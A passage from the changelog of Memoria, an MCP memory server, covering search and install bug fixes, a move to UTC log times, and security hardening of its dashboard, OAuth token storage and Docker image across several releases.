  and was eventually dropped, while the response still counted it as
  accepted. The response now also includes `failed`, the number of events
  that could not be written this time (they stay buffered for retry).
- **Keyword search ignored any word with a non-ASCII letter.** The query
  sanitiser kept only ASCII word characters, so `Müller` became `M ller`,
  `café` became `caf`, and Chinese or Japanese text vanished: the keyword half
  of search matched nothing, and only the vector half could find those
  memories. The words `AND`, `OR`, `NOT` and `NEAR` passed through as search
  operators instead, so a query containing one of them either changed meaning
  or was a syntax error that search swallowed without a word. Every query word
  is now passed as a quoted term. Accents are optional (`cafe` finds `café`).
  Chinese and Japanese words match when the text separates them with spaces,
  as the full-text index does not segment unspaced CJK text. On the retrieval
  eval's English gold set the scores are unchanged, as they should be.
- **The email and Google sources could not be enabled.** Enabling one
  installs its optional dependency (`imapflow` or `googleapis`). That install
  ran inside the Memoria directory (`MEMORIA_DIR`), adding a `package.json`
  and `node_modules` next to your memories, where the adapters could not load
  them. The "is it installed?" check always said no, and on Windows the install
  itself failed. Dependencies now install into `<data dir>/adapter-modules`
  with install scripts disabled, and both the check and the adapters look
  there, and only there: a `node_modules` in a folder above it, such as one
  an earlier install left in the Memoria directory, is not used to find them.
  Their own dependencies still resolve the usual way, so the server now warns
  at startup if such a folder exists, and the store template's `.gitignore`
  excludes `node_modules/`, `package.json` and `package-lock.json`. npm runs
  as its own script under the server's Node binary, with no shell and no
  command lookup, so no file in that directory can stand in for npm. The install also no longer freezes the server while it runs. If an
  earlier attempt left `package.json`, `package-lock.json` or `node_modules`
  in your Memoria directory, you can delete them.
- **The Docker image could not run its default embedding model.** The image
  was built on Alpine Linux, but the runtime behind the local MiniLM model
  ships only for glibc-based Linux, so it could not load there. With the
  default settings (or the reference Cloud Run template, which asks for MiniLM
  explicitly) every embedding failed, and a container started on a store that
  already held memories exited during its first index. The image is now built
  on Debian (`node:26-slim`), and CI checks that the model loads, offline, in
  the image it ships. This had gone unnoticed because the build-time model
  download swallowed the same error (see Security below) and the CI smoke test
  used the lexical fallback.
- Symlinked `.md` files under `memories/` are no longer indexed. The memory
  tools already refused to read or write through a symlink, but indexing
  followed one, so a link pointing outside the store put that file's content
  into search results.
- `scripts/sync-from-claude-memory.sh` imported into the directory the script
  was checked out in, rather than your store, and picked whichever Claude Code
  project had "memoria" in its name. It now uses `MEMORIA_DIR` (default
  `~/.memoria`, like the server) and takes the auto-memory directory as an
  argument, choosing automatically only when there is exactly one.

### Changed

- **Entry times in daily logs are now UTC**, written as `14:05 UTC`. Each
  entry goes into the log for the UTC date on which it is written, but times
  were labelled in the server's local time zone, so on a server west of UTC an
  evening entry showed an evening time inside the next day's log. (A
  collected event keeps its own time in the label, so one that arrives after
  midnight UTC shows its earlier time in the new day's log.) Entries already in your
  logs are unchanged, and the entity compiler, `memory_compact` and
  `memory_stats` read both forms.

### Removed

- `scripts/lib-union-merge.sh`. The docs described it as the way to merge
  daily logs without git, but it needed git itself plus a hook that never
  shipped. The multi-device guide now says plainly that only a git-synced store
  merges two devices' entries in the same daily log.

### Security

- **Dashboard: values from memory files could break out of an HTML
  attribute.** The page's escaping function left quotes unescaped, and file
  names and `related` links from frontmatter went into `data-file="..."`
  attributes. It now escapes all five HTML-significant characters. The page also
  sends a Content-Security-Policy that runs only its own nonce-tagged script,
  and its 21 inline `onclick`-style handlers were replaced by event listeners,
  so markup that slipped past escaping still could not run script. The page
  also refuses to load inside a frame.
- **OAuth access tokens and authorization codes are stored hashed** (SHA-256)
  in `tokens.sqlite`, and the logs show a prefix of the hash rather than of the
  token. A copied token database no longer contains a usable credential.
  *Upgrade note:* tokens issued before the upgrade stop working, so connected
  OAuth clients (such as claude.ai) sign in again once. Tokens lived for 24
  hours anyway. Clients using the static API key are unaffected.
- `tokens.sqlite` is created readable by its owner only (`0600`). Before, it
  was created with the default permissions and there was a window before they
  were tightened.
- The auto-generated encryption key file, `collector.key`, is likewise created
  owner-only from the first byte on Linux and macOS (on Windows it inherits
  the data folder's permissions), and never over an existing key. Two
  processes starting together could each write a key of their own, leaving
  whatever the first had encrypted unreadable. A corrupt or truncated key file
  is now reported by name when the collector starts, not as a confusing
  "Invalid key length" at the first decryption.
- **Docker image:** the runtime image no longer ships the development
  toolchain (TypeScript, Vitest, ESLint and their dependencies). The service
  user no longer owns the application code, so a compromised process cannot
  rewrite it; it owns only `/data` and the model cache. The embedding model
  download at build time no longer fails silently. A failure now fails the
  build, where before the image quietly fetched the model on first use (skip
  the download with `--build-arg PREFETCH_MODEL=false`). CI checks all three
  on the built image.
- OAuth redirects to `localhost` / `127.0.0.1` must use `http` or `https`.
  Other schemes with a local host were accepted.
- Documented `MEMORIA_TOKEN_DB_DIR`, `MEMORIA_OAUTH_CLIENT_ID` and
  `MEMORIA_FILE_WATCHER_ROOTS`, which were read but missing from the
  configuration table. The code comment on the token database now matches what
  the code does: it defaults to the data directory.

## [0.2.0] — 2026-09-23

First release published to npm, as **`@agrippa87/memoria-mcp`**. The name
planned for 0.1.0, `@memoria/mcp`, turned out to be unavailable — the
`@memoria` npm organisation belongs to an unrelated project — so it was never
published. Do not install anything under `@memoria/*` expecting this project.

### Changed

- **Gentler default guidance to connected clients.** The server description and
  the `memory_daily` tool previously told every client that each session MUST
  write a daily log entry and that a session without one "is a failed session".
  That was the maintainer's own workflow, stated as a rule for everyone. Both
  now encourage logging what is worth keeping, and say routine sessions need no
  entry. If you want the stricter discipline, put it in your own instructions
  (a `CLAUDE.md`, a hook). The description is now defined once and shared by the
  stdio and HTTP servers, so the two cannot drift apart.
- **Requires Node 20 or newer.** `package.json` previously claimed Node 18, but
  `better-sqlite3` supports nothing older than 20, so an install on Node 18
  could not have worked. The declared range now tells the truth.
- Upgraded `js-yaml` 4 → 5, the library that reads and writes every memory
  file's frontmatter. **The file format is unchanged**: across 190 real
  frontmatter blocks, v5 parses to identical values and writes byte-identical
  YAML. Two things needed care. v5 has no default export, and under this
  project's TypeScript settings the old `import yaml from "js-yaml"` still
  compiled — then failed at link time in Node, which would have stopped the
  server starting. And v5's core schema stopped quoting `yes`, `no`, `on` and
  `off` on write; Memoria reads those correctly either way, but YAML 1.1 readers
  such as PyYAML would see booleans, so the write schema restores the quotes.
  A new round-trip test pins that every string written comes back identical.

### Security

- Replaced the unmaintained `@xenova/transformers` with its maintained
  successor `@huggingface/transformers` v3, and pinned `sharp` to a patched
  release. This clears all five open advisories — four high and one critical —
  which all descended from that one optional dependency's `onnx-proto` /
  `protobufjs` chain. `npm audit` now reports zero vulnerabilities.

### Fixed

- Pinned the local embedding model to its int8 weights (`dtype: "q8"`).
  transformers.js v3 changed the default to fp32 under the same model id, which
  would have shifted the vector space by cosine 0.993 — close enough to look
  correct, and invisible to the provider-change check, which keys on provider
  name and dimension. Existing stores would have silently mixed two vector
  spaces. Vectors are now byte-identical to every previously written index, and
  `npm run verify:vectors` guards that going forward.

### Added

- `scripts/verify-vector-space.mjs` and a committed reference-vector fixture:
  a regression guard asserting the local embedding provider still produces the
  same vectors. Run it whenever the embedding dependency, model id or dtype
  changes.
- CI now builds the Docker image and smoke-tests it against `/health`. Nothing
  previously exercised the Dockerfile, so a base-image or native-module break
  could reach `main` unverified.

## [0.1.0] — 2026-08-25

First public release. The server had been running as the maintainer's daily
driver since spring 2026; this release is the extraction of that work into a
clean, public repository. Development history before this point lives in a
private repo that cannot be published — it is a memory store, not just code —
so the public history starts here.

### Added

- **MCP server** with two transports: stdio for Claude Code, and Streamable
  HTTP/SSE with full OAuth 2.1 (authorization code + mandatory PKCE S256,
  client credentials, RFC 7591 dynamic registration, RFC 8414/9728 discovery)
  for claude.ai and other remote clients.
- **17 MCP tools** — search, read, write with write-time dedup, list, index
  rebuild, daily logs, optimize, reflect, stats, lint, compile, compact, entity
  compilation, and four collector controls.
- **Hybrid retrieval**: `0.2 × recency + 0.3 × importance + 0.5 × relevance`,
  where relevance is `0.7 × vector cosine + 0.3 × FTS5 BM25`. Three embedding
  providers auto-selected: OpenAI `text-embedding-3-small` → local
  `all-MiniLM-L6-v2` (offline) → n-gram hashing. Scan coverage is always
  reported, so partial scans are never silent.
- **Sub-memory collector** (experimental) with adapters for iMessage, macOS
  Calendar, IMAP, Gmail, Google Calendar, Google Drive and user-defined custom
  sources; consent gating, privacy tiers, AES-256-GCM encryption at rest, a
  ring buffer with backpressure, and no-silent-loss ingestion guarantees.
- **Web dashboard** with a cross-linked wiki view, journal, memory browser and
  source management, behind an httpOnly session cookie.
- **Claude Code plugin** — `/plugin marketplace add Agripp87/memoria_mcp` then
  `/plugin install memoria@memoria` registers the MCP server and the sync
  hooks. First launch bootstraps its own dependencies.
- **Multi-device sync** (`scripts/sync/`): fail-soft pull/push hooks for any
  git remote, with an optional object-storage mirror hook. Same-day daily-log
  conflicts resolve themselves via git's built-in `union` merge driver, enabled
  by the `.gitattributes` in `store-template/`.
- **Deployment**: multi-stage Docker image (non-root, pre-baked embedding
  model), `docker-compose.yml`, and a reference Cloud Run + GCS FUSE template
  under `deploy/gcp/` with CI/CD and auto-rollback.
- **Python `/ingest` client** (`integrations/orchestrator_hook.py`) for pushing
  events from external agent systems.
- 248 tests with per-file coverage floors, running on Ubuntu and Windows;
  ESLint, Prettier, shellcheck and a full-history gitleaks scan in CI.

### Security

- Documented the trust model honestly in [SECURITY.md](SECURITY.md): Memoria is
  single-tenant, `/authorize` auto-approves (the client secret is what actually
  gates access), and in every shipped network deployment a single static bearer
  key is the only access control. Read it before exposing an instance.
- The collector is shipped but labelled **experimental** — it is the most
  personal-data-sensitive and least adversarially tested surface.

### Notes

- Package names: `memoria-mcp` reserved on PyPI. The npm name planned here,
  `@memoria/mcp`, was never published — that scope belongs to an unrelated
  project. See 0.2.0 for the real one.
- Known limitations — single static key, partial coverage of the tool handlers
  and dashboard JS, no staging environment, and a single-writer scaling ceiling
  from the SQLite index living on a FUSE mount — are listed in the
  [README](README.md#known-limitations) rather than glossed over.

[Unreleased]: https://github.com/Agripp87/memoria_mcp/compare/v0.3.4...HEAD
[0.3.4]: https://github.com/Agripp87/memoria_mcp/compare/v0.3.3...v0.3.4
[0.3.3]: https://github.com/Agripp87/memoria_mcp/compare/v0.3.2...v0.3.3
[0.3.2]: https://github.com/Agripp87/memoria_mcp/compare/v0.3.1...v0.3.2
[0.3.1]: https://github.com/Agripp87/memoria_mcp/compare/v0.2.1...v0.3.1
[0.3.0]: https://github.com/Agripp87/memoria_mcp/compare/v0.2.1...344fab6
[0.2.1]: https://github.com/Agripp87/memoria_mcp/compare/v0.2.0...v0.2.1
[0.2.0]: https://github.com/Agripp87/memoria_mcp/compare/v0.1.0...v0.2.0
[0.1.0]: https://github.com/Agripp87/memoria_mcp/releases/tag/v0.1.0
